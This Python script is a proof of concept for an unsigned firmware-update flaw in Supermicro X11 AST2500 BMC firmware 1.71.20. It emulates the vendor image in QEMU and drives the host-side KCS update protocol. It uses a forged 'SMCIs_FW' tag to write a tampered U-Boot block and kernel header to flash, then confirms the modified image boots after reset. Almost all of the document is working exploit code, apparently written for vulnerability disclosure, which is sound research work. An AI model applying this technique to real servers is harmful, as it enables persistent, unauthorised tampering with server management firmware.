#!/usr/bin/env python3
"""PoC for the unsigned KCS firmware-update path of Supermicro X11 AST2500 BMC firmware 1.71.20 (B08-23).

Full-system emulation: the unmodified 32 MB vendor image is booted on QEMU's `ast2500-evb` machine
(ARM1176, mx25l25635e flash).  The PoC stops U-Boot at its `ast#` prompt - the state in which the vendor
KCS update service is listening (kcs_poll() runs in the idle loop, 0x27f18) - and then plays the host-side
update tool (Supermicro AlUpdate):

    SendBlockInfo (netFn 0x3E / cmd 0x14)  { BurnAddr, EraseSize, ImageSize: big-endian; blk, count }
    data messages (cmd 0x15)                image bytes of that block (<= 93 bytes per message, the
                                            last one flagged)
    ...                                     ... for every block
    status (cmd 0x17)                       what the tool polls
    -> U-Boot stages the bytes, looks for the 26-byte "SMCIs_FW" constant and, if present, erases and
       writes every block to the host-chosen flash address ("BURN COMPLETE !!"), progress = 100 %.

How the host link is emulated ("wire" mode, default)
    The AST2500 LPC block (0x1E789000) is modelled by QEMU's aspeed.lpc device: the BMC side of the KCS
    channel (IDR1 0x1E789024 / STR1 0x1E78903C) behaves like hardware - a BMC read of IDR1 clears the
    input-buffer-full bit - but nothing plays the host.  The PoC does: once per poll iteration it stops the
    VM at the kcs_poll() entry (0x27f18, hardware breakpoint), writes IDR1 = byte and STR1 = IBF (+ CD for
    command writes) exactly as a host write to I/O port 0xCA3 / 0xCA2 would, steps over the breakpoint and
    lets one iteration run.  The unmodified vendor ISR (0x27bc4) consumes every byte with its own state
    machine (WRITE_START 0x61 / data / WRITE_END 0x62 + last byte), kcs_poll() dispatches the message, and
    every gate, parser and the burn loop is vendor code running on the emulated flash.  No vendor
    instruction or data is patched.

Two sessions are run from a pristine copy of the image:

    control : identical session, but ONE byte of the "SMCIs_FW" constant is flipped
              -> "[error] Cannot find a FW tag.", status byte 0xcc, flash untouched
    attack  : forged tag (28 attacker-chosen bytes that merely satisfy the three constant
              comparisons) -> bootloader rodata and the kernel uImage header (name replaced, header CRC
              recomputed, payload CRC broken) are written
              -> after reset the modified loader runs and boots the tampered kernel header without
                 any complaint (verify=no skips the payload CRC step)

Usage:  kcs_burn_poc.py <workdir> <SMT_X11AST2500_171_20.bin> [control,attack] [wire|msg]
"""
import hashlib, json, os, struct, sys, time, zlib

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import bmcemu as B

CHUNK = 0x5D                      # payload bytes per cmd 0x15 message (vendor ISR caps a message at 0x60)
NETFN = 0xF8                      # netFn 0x3E (OEM), LUN 0 -- first byte AlUpdate puts on the wire
FORGED_TAG = b"SMCIs_FW\x01\x71ATTACKERqFORGED01\x17"      # 28 bytes; only [0..7], [+0x12], [+0x1b] are checked
OLD_BANNER = b"U-Boot 2013.01 (Feb 05 2019 - 10:33:10)"
NEW_BANNER = b"U-Boot 2013.01 (UNSIGNED-UPDATE POC 23)"      # same length as the original
IMG_NAME = b"UNSIGNED-UPDATE PoC B08-23"
POLL_ENTRY = 0x27F18              # kcs_poll()  (link address; runtime = link + reloc offset)
KCS_DATAIN = 0x1E789024           # KCS IDR1: host -> BMC byte (vendor ISR uses base 0x1E789024, [ctx+0x474]);
                                  # +0x0C = ODR1, +0x18 = STR1 (bit1 IBF, bit3 CD = command write)
KCS_WRITE_START, KCS_WRITE_END = 0x61, 0x62

assert len(FORGED_TAG) == 28 and FORGED_TAG[0x12] == 0x71 and FORGED_TAG[0x1B] == 0x17
assert len(OLD_BANNER) == len(NEW_BANNER) and len(IMG_NAME) <= 32
assert 3 + CHUNK <= 0x60          # netFn + cmd + flag + payload = 0x60 bytes = ISR limit


def blocks(flash, good_tag):
    """(BurnAddr, ImageSize bytes) list in vendor layout; the last block (U-Boot env) is always bypassed."""
    kernel = bytearray(flash[0x1400000:0x1410000])          # first 64 KiB of the kernel partition
    kernel[0x18:0x1C] = b"\0" * 4                           # uImage ih_dcrc = 0  (payload CRC left broken)
    kernel[0x20:0x40] = IMG_NAME.ljust(32, b"\0")           # attacker text in the image-name field
    kernel[4:8] = b"\0" * 4
    kernel[4:8] = struct.pack(">I", zlib.crc32(bytes(kernel[:0x40])) & 0xFFFFFFFF)   # ih_hcrc: plain CRC32, recomputed
    ub = bytearray(flash[0x20000:0x30000])                  # U-Boot rodata block (banner, default environment)
    assert ub.count(OLD_BANNER) == 1 and ub.count(b"bootdelay=2\0") == 1
    ub = ub.replace(OLD_BANNER, NEW_BANNER).replace(b"bootdelay=2\0", b"bootdelay=7\0")
    carrier = bytearray(b"\x41" * 0xFFC0)                   # 64 KiB image whose tail carries the tag
    carrier += FORGED_TAG if good_tag else b"X" + FORGED_TAG[1:]
    carrier += b"\0" * (0x10000 - len(carrier))
    return [(0x1400000, bytes(kernel)), (0x20000, bytes(ub)),
            (0x16F0000, bytes(carrier)), (0x1FC0000, b"\x5a" * 0x40)]


def reloc_offset(vm, flash):
    """U-Boot relocates itself to DDR at boot: runtime address = link address (== flash offset) + offset."""
    ub = flash[:0x40000]
    for _ in range(5):
        vm.rsp.interrupt()
        pc = vm.rsp.regs()[15] & ~3
        for win in (0x40, 0x20, 0x10):      # instruction words are copied verbatim; literal pools are fixed up
            pat = vm.rsp.read_mem(pc, win)
            li = ub.find(pat)
            while li >= 0:
                off = pc - li
                if off > 0 and off & 3 == 0:
                    ok_code = vm.rsp.read_mem(POLL_ENTRY + off, 16) == flash[POLL_ENTRY:POLL_ENTRY + 16]
                    ok_reg = vm.rsp.read_mem(B.UB_BASE + off + 0x470, 8) == struct.pack("<II", 0x1E789000, KCS_DATAIN)
                    ok_stage = vm.rsp.u32(B.STAGE_PTR + off) == 0x81000000
                    if ok_code and ok_reg and ok_stage:
                        return off
                li = ub.find(pat, li + 4)
        vm.rsp.cont()
        time.sleep(0.3)
    raise RuntimeError("cannot locate running U-Boot code in the image")


class KcsLink:
    """Host side of the IPMI KCS link between the server and the BMC, as seen by the vendor U-Boot code.

    Vendor semantics (from kcs_poll 0x27f18 / kcs_isr 0x27bc4): the ISR runs only while status bit 1
    (input-buffer-full) is set; bit 3 (command/data) tells a command write from a data write.
    """

    def __init__(self, vm, off, mode):
        self.vm, self.off, self.mode = vm, off, mode
        self.ctx = B.UB_BASE + off
        self.bp = POLL_ENTRY + off            # kcs_poll() entry - one stop per poll iteration
        self.trace = []
        self.writes = 0

    def arm(self):
        """VM is stopped (reloc_offset() leaves it interrupted): arm the breakpoint and stop at the poll entry."""
        self.vm.rsp.fast()
        self.vm.rsp.bp_set(self.bp)
        self.vm.rsp.cont_wait(30)          # stopped at the start of a poll iteration

    def _regs(self, byte, status):
        regs = bytearray(0x1C)             # 0x1E789024 .. 0x1E78903F: data-in, command, status
        regs[0], regs[0xC], regs[0x18] = byte, 0, status
        self.vm.rsp.write_mem(KCS_DATAIN, bytes(regs))

    def resume(self, rearm=True):
        """Run exactly one poll iteration.  QEMU re-triggers a breakpoint on a plain continue, so use the
        gdb-style step-over: remove breakpoint, execute the breakpointed instruction, re-insert, continue."""
        self.vm.rsp.bp_del(self.bp)
        self.vm.rsp.cmd("s", 30)
        if rearm:
            self.vm.rsp.bp_set(self.bp)
            self.vm.rsp.cont_wait(30)      # next iteration: stopped again at the kcs_poll() entry
        else:
            self.vm.rsp.cont()             # let the VM run: dispatch, burn loop, ...

    def host_write(self, is_cmd, byte, trace=False):
        """One host write to the KCS command (I/O port 0xCA2) or data (0xCA3) port of the BMC.
        QEMU's aspeed.lpc model clears IBF when the vendor ISR reads IDR, so no further poking is needed."""
        regs = bytearray(0x1C)             # 0x1E789024 .. 0x1E78903F: IDR1, ODR1, STR1
        regs[0], regs[0xC], regs[0x18] = byte, 0, (0x0A if is_cmd else 0x02)   # IBF=1, CD=1 for command writes
        self.vm.rsp.write_mem(KCS_DATAIN, bytes(regs))
        self.resume()
        self.writes += 1
        if trace:
            st = self.vm.rsp.read_mem(self.ctx + 1, 1)[0]           # [ctx+1] = ISR line state
            cnt = self.vm.rsp.read_mem(self.ctx + B.MSG_LEN_OFF, 1)[0]
            self.trace.append("%s 0x%02x   -> line state %d, msg len %d, msg[0..7] = %s" % (
                "cmd " if is_cmd else "data", byte, st, cnt, self.vm.rsp.read_mem(self.ctx + 2, 8).hex()))

    def send(self, msg, final=False, trace=False):
        """Deliver one IPMI message exactly as a host KCS driver does: WRITE_START, all bytes but the last,
        WRITE_END, last byte -> the vendor ISR (0x27bc4) assembles it and kcs_poll() dispatches it."""
        assert 2 <= len(msg) <= 0x60
        if self.mode == "wire":
            self.host_write(True, KCS_WRITE_START, trace)
            for b in msg[:-1]:
                self.host_write(False, b, trace)
            self.host_write(True, KCS_WRITE_END, trace)
            regs = bytearray(0x1C)
            regs[0], regs[0x18] = msg[-1], 0x02
            self.vm.rsp.write_mem(KCS_DATAIN, bytes(regs))    # last byte: ISR raises "message complete"
            self.writes += 1
        else:                               # fallback: put the assembled message straight into the ISR buffer
            self.vm.rsp.write_mem(self.ctx + 2, msg)    # bytes the ISR stores: [2]=netFn, [3]=cmd, [4..]=data
            self.vm.rsp.write_mem(self.ctx + B.MSG_LEN_OFF, bytes([len(msg)]))
            self.vm.rsp.write_mem(self.ctx + 0xCB, b"\x01")
            self.vm.rsp.write_mem(self.ctx + B.MSG_COMPLETE, b"\x01")
            regs = bytearray(0x1C)
            regs[0], regs[0x18] = 0x68, 0x02              # IBF set so that kcs_poll() reaches its dispatch step
            self.vm.rsp.write_mem(KCS_DATAIN, bytes(regs))
        self.resume(rearm=not final)

    def status(self):
        """cmd 0x17: returns the (completion code, progress) bytes the BMC hands back to the host."""
        self.vm.rsp.interrupt()
        self.vm.rsp.bp_set(self.bp)
        self.vm.rsp.cont_wait(30)
        self.send(bytes([NETFN, 0x17]))                 # VM ends stopped at the next poll entry
        code, prog = self.vm.rsp.read_mem(self.ctx + 0x64, 2)   # [ctx+0x64]=completion code, [ctx+0x65]=progress
        self.vm.rsp.bp_del(self.bp)
        self.vm.rsp.cont()
        return code, prog


def con_cmd(vm, cmd, wait=1.5):
    st = len(vm.con.snapshot())
    vm.con.send(cmd + "\n")
    time.sleep(wait)
    return vm.con.snapshot()[st:].decode("latin1")


def diff_pages(a, b):
    """4 KiB pages that differ between two equally sized images, merged into ranges."""
    out, start = [], None
    for i in range(0, len(a), 0x1000):
        if a[i:i + 0x1000] != b[i:i + 0x1000]:
            if start is None:
                start = i
        elif start is not None:
            out.append((start, i)); start = None
    if start is not None:
        out.append((start, len(a)))
    return ["%08x-%08x" % r for r in out]


def session(work, name, image, good_tag, mode):
    flash = open(image, "rb").read()
    vm = B.Vm(os.path.join(work, name), image).attach()
    out = {}
    try:
        vm.rsp.cont()
        vm.con.expect("Hit any key to stop autoboot", 90)
        vm.con.send(" ")                                    # stay in U-Boot: the KCS update service keeps polling
        vm.con.expect("ast# ", 30)
        time.sleep(0.5)
        off = reloc_offset(vm, flash)
        link = KcsLink(vm, off, mode)
        link.arm()
        blk = blocks(flash, good_tag)
        t0, nmsg = time.time(), 0
        for i, (addr, data) in enumerate(blk):
            mark = len(vm.con.snapshot())
            link.send(bytes([NETFN, 0x14]) + struct.pack(">III", addr, 0x10000, len(data)) + bytes([i, len(blk)]),
                      trace=(i == 0))
            nmsg += 1
            for p in range(0, len(data), CHUNK):
                last_of_image = p + CHUNK >= len(data)
                # data byte [4] = 1 marks the last message of an image: only then does ReceiveFWData()
                # advance the completed-image counter that is later compared with `count` (tag check)
                link.send(bytes([NETFN, 0x15, 1 if last_of_image else 0]) + data[p:p + CHUNK],
                         final=good_tag and i == len(blk) - 1 and last_of_image)
                nmsg += 1
                if nmsg % 400 == 0:
                    print("   %d messages, block %d, %.0fs" % (nmsg, i, time.time() - t0), flush=True)
        out["session"] = {"mode": mode, "kcs_messages": nmsg, "host_bytes_written": link.writes + 1,
                          "image_bytes": sum(len(d) for _, d in blk), "seconds": round(time.time() - t0, 1),
                          "reloc_off": "%#x" % off}
        out["kcs_trace_first_message"] = link.trace
        out["send_block_info_lines"] = vm.con.snapshot()[mark:].decode("latin1")
        if good_tag:
            vm.con.expect("BURN COMPLETE", 180)
            time.sleep(2)
        else:
            out["ucburn_after"] = vm.rsp.read_mem(link.ctx + B.UCBURN - B.UB_BASE, 1)[0]
            out["completed_images_after"] = vm.rsp.read_mem(link.ctx + B.BLKCOUNT - B.UB_BASE, 1)[0]
            out["stage_offset_after"] = vm.rsp.u32(link.ctx + B.RECEIVED - B.UB_BASE)
            vm.rsp.bp_del(link.bp)
            vm.rsp.cont()
        code, prog = link.status()
        out["status_completion"] = "0x%02x" % code
        out["status_progress"] = prog
        after = open(vm.flash, "rb").read()                    # what the vendor burn loop wrote
        out["flash_sha256_after"] = hashlib.sha256(after).hexdigest()
        console = open(vm.serial_log, "rb").read()
        with open(os.path.join(work, name + "_console.log"), "wb") as f:
            f.write(console)
        if not good_tag:                                       # nothing was burned: inspect in place
            out["md_kernel_header"] = con_cmd(vm, "md.b 1400000 40")
            out["md_uboot_banner"] = con_cmd(vm, "md.b 2aa4c 30")
            out["md_carrier_tail"] = con_cmd(vm, "md.b 16fffc0 20")
            out["iminfo_kernel"] = con_cmd(vm, "iminfo 1400000")
        else:
            # A few seconds after "Ready to reset BMC..." the BMC resets by itself (U-Boot prints dots until
            # the watchdog fires); with -no-reboot QEMU exits.  Boot the resulting flash image again.
            try:
                vm.p.wait(180)
            except Exception:
                pass
            vm.close()
            vm2 = B.Vm(os.path.join(work, name + "_reboot"), vm.flash, gdb=False).attach()
            try:
                vm2.con.expect("Hit any key to stop autoboot", 180)     # counts down from 7 now
                vm2.con.send(" ")
                vm2.con.expect("ast# ", 30)
                out["reboot_md_kernel_header"] = con_cmd(vm2, "md.b 1400000 40")
                out["reboot_iminfo_kernel"] = con_cmd(vm2, "iminfo 1400000")
                out["reboot_md_uboot_banner"] = con_cmd(vm2, "md.b 2aa4c 28")
                out["reboot_printenv"] = con_cmd(vm2, "printenv smcifcheck bootdelay verify")
                vm2.con.send("boot\n")                                # continue as the bootcmd would
                vm2.con.expect("Linux version 3.18.0", 300)
                time.sleep(1.5)
                reboot = open(vm2.serial_log, "rb").read()
            finally:
                vm2.close()
            with open(os.path.join(work, name + "_reboot_console.log"), "wb") as f:
                f.write(reboot)
        with open(os.path.join(work, name + "_result.json"), "w") as f:
            json.dump(out, f, indent=1)
        return out, after
    finally:
        if vm.p.poll() is None:
            vm.close()


def main():
    work, image = os.path.abspath(sys.argv[1]), os.path.abspath(sys.argv[2])
    todo = sys.argv[3].split(",") if len(sys.argv) > 3 else ["control", "attack"]
    mode = sys.argv[4] if len(sys.argv) > 4 else "wire"
    os.makedirs(work, exist_ok=True)
    pristine = open(image, "rb").read()
    summary = {"image_sha256": hashlib.sha256(pristine).hexdigest(), "mode": mode}
    base_control = os.path.join(work, "control", "flash.bin")
    for name in todo:
        good = (name == "attack")
        print("=== session", name, flush=True)
        out, after = session(work, name, image, good, mode)
        base = pristine if not good else open(base_control, "rb").read()
        out["changed_pages"] = diff_pages(base, after)
        out["changed_pages_reference"] = "pristine image (writes done by U-Boot itself at boot)" if not good \
            else "flash of the control session (identical boot, no burn)"
        with open(os.path.join(work, name + "_result.json"), "w") as f:
            json.dump(out, f, indent=1)
        summary[name] = {k: out[k] for k in ("session", "status_completion", "status_progress", "changed_pages",
                                             "changed_pages_reference", "flash_sha256_after")}
        if not good:
            summary[name].update({k: out[k] for k in ("ucburn_after", "completed_images_after")})
        print(json.dumps(summary[name], indent=1), flush=True)
    with open(os.path.join(work, "summary_" + "_".join(todo) + ".json"), "w") as f:
        json.dump(summary, f, indent=1)


if __name__ == "__main__":
    main()
